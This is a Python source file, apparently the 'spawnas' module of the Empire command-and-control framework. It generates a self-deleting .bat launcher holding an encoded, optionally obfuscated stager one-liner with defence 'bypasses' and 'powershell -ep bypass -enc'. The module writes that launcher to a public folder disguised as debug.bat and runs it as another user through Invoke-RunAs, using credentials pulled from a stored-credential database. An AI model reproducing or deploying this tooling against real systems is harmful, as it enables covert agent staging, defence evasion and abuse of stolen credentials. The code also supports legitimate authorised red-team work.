from empire.server.core.db.base import SessionLocal
from empire.server.core.exceptions import (
    ModuleValidationException,
    StagerGenerationException,
)
from empire.server.core.module_context import ModuleContext
from empire.server.core.module_models import ModuleResult
from empire.server.core.transport import Carrier
from empire.server.listeners.pivot.base import PIVOT_LISTENER_MODULES

MAX_BAT_LAUNCHER_CHARS = 8192


def _bat_launcher(  # noqa: PLR0913
    main_menu,
    listener_name,
    *,
    language="powershell",
    delete=True,
    obfuscate=False,
    obfuscation_command=r"Token\All\1",
    bypasses="",
):
    """Build a .bat launcher: ``start /B <one-liner>``, self-deleting if ``delete``.

    Raises StagerGenerationException if the listener has no Host, the Language is
    unsupported for the listener type, or the one-liner exceeds the length limit.
    """
    with SessionLocal() as db:
        listener = main_menu.listenersv2.get_by_name(db, listener_name)
        host = listener.options["Host"]["Value"]
        listener_module = listener.module

    if not host:
        raise StagerGenerationException("Error in launcher command generation.")

    stagergen = main_menu.stagergenv2
    launcher = ""
    # A pivot child gets the same one-liners; they stage it through the parent.
    if listener_module == "http" or listener_module in PIVOT_LISTENER_MODULES:
        if language == "powershell":
            launcher = stagergen.generate_launcher(
                listener_name=listener_name,
                language="powershell",
                encode=True,
                obfuscate=obfuscate,
                obfuscation_command=obfuscation_command,
                bypasses=bypasses,
            )
        elif language in ["csharp", "ironpython"]:
            oneliner = stagergen.generate_launcher(
                listener_name,
                language=language,
                carrier=Carrier.POWERSHELL_ENC,
                obfuscate=obfuscate,
                obfuscation_command=obfuscation_command,
                bypasses=bypasses,
            )
            launcher = (
                f"powershell.exe -nop -ep bypass -w 1 -enc {oneliner.split('-enc ')[1]}"
            )
        elif language == "go":
            launcher = stagergen.generate_go_exe_oneliner(
                language=language,
                obfuscate=obfuscate,
                obfuscation_command=obfuscation_command,
                encode=True,
                listener_name=listener_name,
                bypasses=bypasses,
            )
    elif language == "powershell":
        launcher = stagergen.generate_launcher(
            listener_name=listener_name,
            language="powershell",
            encode=True,
            obfuscate=obfuscate,
            obfuscation_command=obfuscation_command,
            bypasses=bypasses,
        )
    else:
        raise StagerGenerationException(
            f"spawnas does not support Language={language} with a "
            f"{listener_module} listener."
        )

    if len(launcher) > MAX_BAT_LAUNCHER_CHARS:
        raise StagerGenerationException(
            f"Launcher code is greater than {MAX_BAT_LAUNCHER_CHARS} characters."
        )

    code = f"@echo off\nstart /B {launcher}"
    if delete:
        code += '\ntimeout /t 1 > nul\ndel "%~f0"'
    return code


class Module:
    @staticmethod
    def generate(context: ModuleContext) -> ModuleResult:
        main_menu = context.main_menu
        params = dict(context.params)
        # if a credential ID is specified, try to parse
        cred_id = params["CredID"]
        if cred_id != "":
            with SessionLocal() as db:
                cred = main_menu.credentialsv2.get_by_id(db, cred_id)

                if not cred:
                    raise ModuleValidationException("CredID is invalid")

                if cred.domain != "":
                    params["Domain"] = cred.domain
                if cred.username != "":
                    params["UserName"] = cred.username
                if cred.password != "":
                    params["Password"] = cred.password

        launcher_code = _bat_launcher(
            main_menu,
            params["Listener"],
            language=params["Language"],
            delete=True,
            obfuscate=bool(params["Obfuscate"]),
            obfuscation_command=params["ObfuscateCommand"]
            if params["Obfuscate"]
            else r"Token\All\1",
            bypasses=params["Bypasses"],
        )

        # PowerShell code to write the launcher.bat out
        script_end = r'$tempLoc = "$env:public\debug.bat"'
        script_end += '\n$batCode = @"\n' + launcher_code + '\n"@\n'
        script_end += "$batCode | Out-File -Encoding ASCII $tempLoc ;\n"
        script_end += '"Launcher bat written to $tempLoc `n";\n'

        script_end += "\nInvoke-RunAs "
        script_end += "-UserName {} ".format(params["UserName"])
        script_end += "-Password '{}' ".format(params["Password"])

        domain = params["Domain"]
        if domain and domain != "":
            script_end += f"-Domain {domain} "

        script_end += r'-Cmd "$env:public\debug.bat"'

        return context.finish(script_end)
